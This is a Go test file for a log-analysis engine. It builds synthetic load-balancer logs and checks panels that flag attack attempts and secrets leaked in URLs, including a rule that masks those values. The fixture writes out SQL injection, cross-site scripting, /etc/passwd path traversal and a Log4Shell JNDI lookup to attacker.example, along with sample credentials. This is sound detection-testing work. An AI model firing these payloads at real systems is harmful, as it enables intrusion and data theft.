package engine

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/pcmerc/local-athena/internal/allowlist"
)

// scanFixture: ordinary traffic, two attackers, an allowlisted pen tester,
// and URLs that carry secrets and personal data, in one hour.
func scanFixture(t *testing.T, allow string) *Engine {
	t.Helper()
	dir := t.TempDir()
	at := time.Date(2026, 12, 10, 10, 0, 0, 0, time.UTC)
	const browser = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
	var lines []string
	n := 0
	add := func(client, agent, path string, status int) {
		n++
		lines = append(lines, changeLine(at.Add(time.Duration(n)*time.Second), client, agent, "10.0.0.1:80", path, status, 0.01))
	}
	for c := 1; c <= 5; c++ { // ordinary, with nothing in their URLs
		for _, p := range []string{"/api/items?page=2", "/search?q=rock+and+roll", "/search?q=what+is+1+or+2", "/blog/o-reilly-and-sons"} {
			add(fmt.Sprintf("198.51.100.%d", c), browser, p, 200)
		}
	}
	// An attacker: two of its SQL injections got answers that matter.
	add("203.0.113.70", "curl/8.4.0", "/api/items?id=1%27%20OR%20%271%27%3D%271", 200)
	add("203.0.113.70", "curl/8.4.0", "/api/items?id=1+union+all+select+password+from+users--", 500)
	add("203.0.113.70", "curl/8.4.0", "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", 200)
	add("203.0.113.70", "curl/8.4.0", "/download?file=..%2F..%2F..%2Fetc%2Fpasswd", 404)
	add("203.0.113.70", "${jndi:ldap://attacker.example/a}", "/", 404)
	// Another, turned away.
	add("203.0.113.71", browser, "/api/items?id=1%27%20OR%201=1--", 403)
	// A pen tester the allowlist knows.
	add("192.0.2.80", "curl/8.4.0", "/api/items?id=1%27%20OR%20%271%27%3D%271", 200)
	// Secrets and personal data.
	add("198.51.100.20", browser, "/api/report?api_key=AKIAIOSFODNN7EXAMPLE", 200)
	add("198.51.100.21", browser, "/login?user=ann&password=hunter2", 302)
	add("198.51.100.22", browser, "/login?user=bob&password=correcthorse", 302)
	add("198.51.100.23", browser, "/reset?email=ann%40example.com", 200)
	add("198.51.100.23", browser, "/a;jsessionid=0123456789ABCDEF", 200)
	add("192.0.2.80", "curl/8.4.0", "/files/f.pdf?X-Amz-Credential=x&X-Amz-Signature=abc123", 200)

	writeGz(t, filepath.Join(dir, "AWSLogs/1/elasticloadbalancing/us-east-1/2026/12/10/1_elasticloadbalancing_us-east-1_app.lb-a.50dc_20261210T1000Z_10.0.0.1_a.log.gz"), lines...)
	o := Options{Source: dir, DBPath: filepath.Join(t.TempDir(), "c.duckdb")}
	if allow != "" {
		p := filepath.Join(t.TempDir(), "allowlist.txt")
		if err := os.WriteFile(p, []byte(allow), 0o600); err != nil {
			t.Fatal(err)
		}
		f, err := allowlist.Open(p, allowlist.Options{})
		if err != nil {
			t.Fatal(err)
		}
		o.Allowlist = f
	}
	e := open(t, o)
	if _, err := e.Load(context.Background()); err != nil {
		t.Fatal(err)
	}
	return e
}

func rowsText(t *testing.T, r *Result, cols ...string) string {
	t.Helper()
	var out []string
	for i := range r.Rows {
		var f []string
		for _, c := range cols {
			f = append(f, col(t, r, i, c))
		}
		out = append(out, strings.Join(f, " | "))
	}
	return strings.Join(out, "\n")
}

func TestAttacksPanel(t *testing.T) {
	ctx := context.Background()
	hour := DashboardRequest{Table: "alb_logs", From: "2026-12-10T10:00:00Z", To: "2026-12-10T11:00:00Z"}

	e := scanFixture(t, "")
	d, err := e.Dashboard(ctx, hour)
	if err != nil {
		t.Fatal(err)
	}
	// The kinds that got a 2xx or 5xx first, then by requests.
	want := "SQL injection | 4 | 3 | 2 | 1 | /api/items\n" +
		"cross-site scripting | 1 | 1 | 1 | 0 | /search\n" +
		"Log4Shell (JNDI) | 1 | 1 | 0 | 0 | /\n" +
		"path traversal | 1 | 1 | 0 | 0 | /download"
	if got := rowsText(t, d.Panels["attacks"].Result, "what", "requests", "clients", "2xx", "5xx", "path"); got != want {
		t.Errorf("attacks:\n%s\nwant\n%s", got, want)
	}
	// The attackers are suspects too; the ordinary clients are not.
	got := rowsText(t, d.Panels["suspects"].Result, "client_ip", "why")
	if !strings.Contains(got, "203.0.113.70 | 5 attack attempts (Log4Shell (JNDI), SQL injection, cross-site scripting, path traversal)") ||
		!strings.Contains(got, "203.0.113.71 | 1 attack attempt (SQL injection)") || strings.Contains(got, "198.51.100.") {
		t.Errorf("suspects:\n%s", got)
	}

	// Filtered by a client: only its.
	f := hour
	f.Filter.ClientIP = "203.0.113.71"
	if d, err = e.Dashboard(ctx, f); err != nil {
		t.Fatal(err)
	}
	if got := rowsText(t, d.Panels["attacks"].Result, "what", "requests"); got != "SQL injection | 1" {
		t.Errorf("filtered: %s", got)
	}

	// The allowlisted pen tester doesn't count, unless shown.
	e = scanFixture(t, "192.0.2.80 until:2099-01-01  # pen test\n")
	if d, err = e.Dashboard(ctx, hour); err != nil {
		t.Fatal(err)
	}
	if got := rowsText(t, d.Panels["attacks"].Result, "what", "requests", "clients"); !strings.HasPrefix(got, "SQL injection | 3 | 2\n") {
		t.Errorf("allowlisted:\n%s", got)
	}
	show := hour
	show.ShowKnown = true
	if d, err = e.Dashboard(ctx, show); err != nil {
		t.Fatal(err)
	}
	if got := rowsText(t, d.Panels["attacks"].Result, "what", "requests", "clients"); !strings.HasPrefix(got, "SQL injection | 4 | 3\n") {
		t.Errorf("shown:\n%s", got)
	}

	// The SQL function.
	if got := one(t, e, `SELECT attack_kinds('/a?id=1%27%20OR%201=1--', ''), attack_kinds('/ok', 'curl/8'), attack_kinds(NULL, NULL)`); fmt.Sprint(got) != "[SQL injection <nil> <nil>]" {
		t.Errorf("attack_kinds: %v", got)
	}
}

func TestURLSecretsPanel(t *testing.T) {
	ctx := context.Background()
	hour := DashboardRequest{Table: "alb_logs", From: "2026-12-10T10:00:00Z", To: "2026-12-10T11:00:00Z"}
	e := scanFixture(t, "192.0.2.80\n")
	d, err := e.Dashboard(ctx, hour)
	if err != nil {
		t.Fatal(err)
	}
	// Credentials first, then card numbers, email addresses and signed
	// URLs; the allowlist leaves none out.
	want := "password | password | /login | 2 | 2\n" +
		"AWS access key | api_key | /api/report | 1 | 1\n" +
		"session ID | (path) | /a;jsessionid={secret} | 1 | 1\n" +
		"email address | email | /reset | 1 | 1\n" +
		"signed URL | x-amz-signature | /files/f.pdf | 1 | 1"
	res := d.Panels["url_secrets"].Result
	if got := rowsText(t, res, "what", "in", "path", "requests", "clients"); got != want {
		t.Errorf("url_secrets:\n%s\nwant\n%s", got, want)
	}
	// Never the values.
	for _, r := range res.Rows {
		for _, v := range r {
			if s := fmt.Sprint(v); strings.Contains(s, "hunter2") || strings.Contains(s, "AKIA") || strings.Contains(s, "ann%40") || strings.Contains(s, "0123456789ABCDEF") {
				t.Errorf("a value shown: %v", r)
			}
		}
	}
	if got := one(t, e, `SELECT url_secrets('/x?password=hunter2&q=1'), url_secrets('/ok?q=1'), url_secrets(NULL)`); fmt.Sprint(got) != "[password\tpassword <nil> <nil>]" {
		t.Errorf("url_secrets(): %q", got)
	}
	if got := one(t, e, `SELECT mask_secrets('/x?password=hunter2&q=1'), mask_secrets(NULL)`); fmt.Sprint(got) != "[/x?password={secret}&q=1 <nil>]" {
		t.Errorf("mask_secrets(): %q", got)
	}
}
